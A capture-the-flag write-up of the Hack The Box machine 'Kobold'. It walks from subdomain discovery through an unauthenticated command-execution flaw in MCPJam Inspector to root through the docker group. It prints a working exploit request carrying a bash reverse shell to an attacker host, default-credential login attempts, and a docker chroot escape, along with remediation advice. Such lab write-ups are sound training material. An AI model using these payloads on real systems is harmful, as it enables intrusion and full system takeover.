---
title: "Kobold"
date: 2026-08-01
tags: [linux, web, subdomain-enumeration, MCP, CVE-2026-23744, docker, privesc]
difficulty: easy
platform: HTB
description: "A wildcard TLS certificate leaks a subdomain running MCPJam Inspector v1.4.2, whose /api/mcp/connect endpoint executes attacker-supplied commands with no authentication. Privesc via docker group membership: newgrp to get docker working, then a container mount of the host filesystem to root."
summary: "An MCP inspector that runs any command without a login, then root through Docker"
featured: true
scene: lantern
chain: ["TLS cert", "Subdomain", "MCPJam RCE", "docker group", "root"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | Kobold |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release** | 2026-03-15 |
| **Status** | Retired |
| **Starting Creds** | None |

## TL;DR

- Wildcard SAN `*.kobold.htb` in the TLS cert → `ffuf` vhost fuzzing finds `mcp.kobold.htb` (MCPJam Inspector v1.4.2) and `bin.kobold.htb` (PrivateBin)
- MCPJam's backend is localhost-only on `6274`; the nginx vhost is what exposes it. The exploit fails against port 3552 and only works through `https://mcp.kobold.htb` with `-k`
- `/api/mcp/connect` takes `command` and `args` and runs them unauthenticated (CVE-2026-23744) → reverse shell as `ben`
- `docker` commands return permission denied, but `ben` may join the `docker` group → `newgrp docker` → mount `/` into a container and `chroot` → root

## Tools Used

`nmapfullscan`, `nmap`, `ffuf`, `curl`, `netcat`, `python3` (pty), `docker`

## Setup / Notes

```bash
echo "10.129.x.x kobold.htb mcp.kobold.htb bin.kobold.htb" | sudo tee -a /etc/hosts
```

Both subdomains are found during enumeration, added here together for convenience. All requests to the MCPJam vhost need `-k`, because the certificate is self-signed.

---

## Recon

```bash
nmapfullscan 10.129.x.x
```

```
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to https://kobold.htb/
443/tcp  open  ssl/http nginx 1.24.0 (Ubuntu)
| ssl-cert: Subject: commonName=kobold.htb
| Subject Alternative Name: DNS:kobold.htb, DNS:*.kobold.htb
| Not valid before: 2026-03-15T15:08:55
|_Not valid after:  2125-02-19T15:08:55
| tls-alpn:
|   http/1.1
|   http/1.0
|_  http/0.9
|_http-title: Did not follow redirect to https://kobold.htb/
3552/tcp open  http     Golang net/http server
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Port 80 redirects to `https://kobold.htb/`, so a hostname entry is required immediately.

The certificate is the highest-signal item in the scan. `Subject Alternative Name: DNS:kobold.htb, DNS:*.kobold.htb`. A wildcard SAN exists because the operator needed one certificate to cover multiple subdomains. That's a direct statement that subdomains exist, before any fuzzing.

Port 3552 is a Golang HTTP server. Worth noting but not yet identified.

---

## Enumeration

### A landing page for internal services

![Kobold Operations Suite landing page](/images/writeups/kobold/og.png)

`https://kobold.htb` serves **Kobold Operations Suite**, a "Coming Soon" landing page describing a platform for internal services, automated workflows, AI-powered agents, and containerised applications. Footer leaks `admin@kobold.htb`.

Ports 443 and 3552 serve the same SvelteKit application, identical JS bundle hashes in page source.

### Subdomain fuzzing

Vhost fuzzing sends the same request to the same IP with a varying `Host` header. Non-existent subdomains all return the identical default response, so the baseline size is filtered out and only real vhosts remain.

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u https://kobold.htb/ \
  -H "Host: FUZZ.kobold.htb" \
  -fs 154 -k
```

`-fs 154` filters the wildcard baseline; `-k` skips self-signed cert validation.

| Subdomain | Status | Service |
|---|---|---|
| `mcp.kobold.htb` | 200 | MCPJam Inspector v1.4.2 |
| `bin.kobold.htb` | 200 | PrivateBin 2.0.2 |

### MCPJam Inspector on mcp.kobold.htb

![MCPJam Inspector interface](/images/writeups/kobold/mcp.png)

MCPJam is a local-first development platform for testing MCP (Model Context Protocol) servers.

- **Settings** confirms the version: `MCPJam Version: v1.4.2`
- **Ollama** is pre-configured as the LLM provider and marked as managed, running locally on the target
- **Servers** shows nothing connected, but allows adding external MCP servers
- **Chat** requires authentication (OAuth redirect mismatch error)

![Ollama configured as the managed LLM provider](/images/writeups/kobold/ollama.png)

### Mapping the service topology

Worth doing before exploiting, because three HTTP entry points exist and only one reaches the vulnerable code.

Sending the exploit payload straight to port 3552 fails:

```bash
curl http://10.129.x.x:3552/api/mcp/connect -H "Content-Type: application/json" -d '{...}'
```

```
{"error":"API endpoint not found: /api/mcp/connect","success":false}
```

Port 3552 serves the SvelteKit frontend only. The MCPJam backend listens on `127.0.0.1:6274`, confirmed post-shell from `/proc/net/tcp` (`1882` = 6274). nginx proxies the `mcp.kobold.htb` vhost to that localhost backend.

On this box the backend is therefore not directly exposed to the network. The nginx vhost makes it reachable again.

### PrivateBin on bin.kobold.htb

![PrivateBin 2.0.2 on bin.kobold.htb](/images/writeups/kobold/bin.png)

PrivateBin 2.0.2. Not pursued; no paste IDs surfaced and the MCPJam path produced a shell first. Left untested, not required for the chain.

---

## Foothold → MCPJam Inspector RCE (CVE-2026-23744)

**Affected versions:** <= 1.4.2 (target runs 1.4.2)

### Why it's vulnerable

MCP is a protocol for connecting an LLM to external tool servers. Those servers are typically local processes, so MCPJam's job is to spawn them. "Take a command and run it" is the endpoint's intended function, not a bug.

The bug is the absence of a boundary around that function. `/api/mcp/connect` accepts a `serverConfig` object containing `command` and `args`, spawns the process, and asks for no authentication. Confirmed by exploitation: the values are passed to the OS unsanitised.

By default MCPJam Inspector up to 1.4.2 also listens on `0.0.0.0`, so on every network interface. According to the [advisory](https://github.com/advisories/GHSA-232v-j27c-5pp6) that is the vulnerability: anyone who can reach the port can start a program, without logging in. On this box someone had limited it to `127.0.0.1`, which would have kept me out. But nginx passes `mcp.kobold.htb` on to that same port, and with that it was open again.

### Proving RCE

```bash
nc -lvnp 9001
```

```bash
curl -Lk https://mcp.kobold.htb/api/mcp/connect \
  -H "Content-Type: application/json" \
  -d '{
    "serverConfig": {
      "command": "bash",
      "args": ["-c", "bash -i >& /dev/tcp/10.10.x.x/9001 0>&1"],
      "env": {}
    },
    "serverId": "pwned"
  }'
```

`-k` skips the check of the self-signed certificate. Without it curl stops before it sends anything. `-L` follows a redirect, but this address already starts with `https://`, so I did not need it here.

Shell received as `ben`.

### Shell upgrade

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z, then on attack box: stty raw -echo; fg
export TERM=xterm
```

`user.txt` is in `/home/ben`.

---

## Post-Exploitation

### Arcane looked good and led nowhere

```bash
ps aux | grep -i arcane
# root  1484  /root/arcane_linux_amd64
```

Arcane is a Docker management platform running as root on localhost `46655`. Attractive on paper: anything it controls, it controls as root.

Every candidate endpoint returned 404:

```bash
curl -s http://127.0.0.1:46655/api/v1/containers
curl -s http://127.0.0.1:46655/api/v1/projects
curl -s http://127.0.0.1:46655/api/v1/auth/login \
  -H "Content-Type: application/json" -d '{"username":"admin","password":"admin"}'
curl -s http://127.0.0.1:46655/api/auth/login \
  -H "Content-Type: application/json" -d '{"username":"admin","password":"admin"}'
```

```
404: Page Not Found
```

Environment variables are inaccessible too. The process runs as root and `ben` can't read its `/proc` entry:

```bash
cat /proc/1484/environ
# cat: /proc/1484/environ: Permission denied
```

No usable API surface, no credential leak. Dead end.

### A group that has to be switched on

Docker is installed, but `docker` commands returned permission denied for `ben`. `newgrp docker` changed that. It starts a new shell with `docker` as the active group, and it did not ask for a password. So `ben` is allowed in that group, and that is the way to root.

---

## Privilege Escalation → docker group

### Why it works

The Docker daemon runs as root and its Unix socket is group-owned by `docker`. Anything I ask the daemon to do, it does as root, including bind-mounting a host path into a container. Membership of `docker` is therefore equivalent to root; it is not a privilege boundary and was never designed as one.

The container is just the delivery mechanism. Mounting `/` at `/mnt` and calling `chroot` makes the host's real filesystem the container process's root, and that process is uid 0. Every host-level permission check is bypassed because none of them are consulted. The kernel is asked by root, from a process whose namespace already contains the host's files.

The strange part is why I needed `newgrp`. Linux keeps the members of a group in two files. A login takes its groups from `/etc/group`, and `ben` is not in the `docker` line there. `newgrp` also looks in `/etc/gshadow`, and that file does list him. So a normal shell of `ben` never shows the group, but he can join it whenever he wants.

[0xdf explains this in his writeup](https://0xdf.gitlab.io/2026/08/01/htb-kobold.html) and credits IppSec for finding it. It is a shortcut the maker of the box did not intend. The planned route goes through PrivateBin and Arcane, the two I had left behind.

### Mount the host and take root

```bash
# docker commands return permission denied until this
newgrp docker
id
```

The box has no egress, so `docker run` can't pull. Check what's already local:

```bash
docker images
```

`mysql` is present, so use it as the base:

```bash
docker run -v /:/mnt --rm -it mysql chroot /mnt sh
```

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
```

![Root shell via the docker group](/images/writeups/kobold/root.png)

`root.txt` is in `/root`.

---

## Lessons Learned

- **`id` does not show every group I can use.** It shows the groups of this shell. `/etc/gshadow` can list more members than `/etc/group`, and `newgrp <group>` lets those in without a password. Trying it costs one command.
- **Map entry points before concluding an exploit fails.** The same app answered on 443, 3552, and a vhost, but only the vhost proxied to the vulnerable backend on `127.0.0.1:6274`. A 404 from the wrong port looks identical to a patched target.
- **A reverse proxy can undo a safe setting.** The service only listened on `127.0.0.1`, but nginx passed a public name on to it. Worth asking on every box: who does this service think can reach it?
- **`docker` group = root.** Mount the host filesystem into a container and `chroot`. On air-gapped targets, run `docker images` first, since `docker run` can't pull without egress.
- **Read the certificate during recon.** A wildcard SAN means that subdomains exist, before a single request is fuzzed.

If this were a real network, I would advise the owner to:

- Update MCPJam Inspector to 1.4.3 or later
- Take `mcp.kobold.htb` off the public proxy, or put a login in front of it. A tool for developers should stay on loopback
- Remove `ben` from the `docker` group in `/etc/gshadow` too, and treat everyone who stays in it as root

---

## Commands Reference

```bash
# Setup
echo "10.129.x.x kobold.htb mcp.kobold.htb bin.kobold.htb" | sudo tee -a /etc/hosts

# Recon
nmapfullscan 10.129.x.x

# Enumeration
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u https://kobold.htb/ -H "Host: FUZZ.kobold.htb" -fs 154 -k

# Foothold
nc -lvnp 9001
curl -Lk https://mcp.kobold.htb/api/mcp/connect \
  -H "Content-Type: application/json" \
  -d '{"serverConfig":{"command":"bash","args":["-c","bash -i >& /dev/tcp/10.10.x.x/9001 0>&1"],"env":{}},"serverId":"pwned"}'

# Shell upgrade
python3 -c 'import pty;pty.spawn("/bin/bash")'
stty raw -echo; fg
export TERM=xterm

# Post-ex
ps aux | grep -i arcane
id

# Privesc
newgrp docker
docker images
docker run -v /:/mnt --rm -it mysql chroot /mnt sh
```

---

## References

- [CVE-2026-23744, MCPJam Inspector unauthenticated RCE](https://nvd.nist.gov/vuln/detail/CVE-2026-23744)
- [0xdf: Kobold, with the explanation of `/etc/gshadow`](https://0xdf.gitlab.io/2026/08/01/htb-kobold.html)
- [Model Context Protocol specification](https://modelcontextprotocol.io)
- [Docker daemon socket and the `docker` group](https://docs.docker.com/engine/security/)
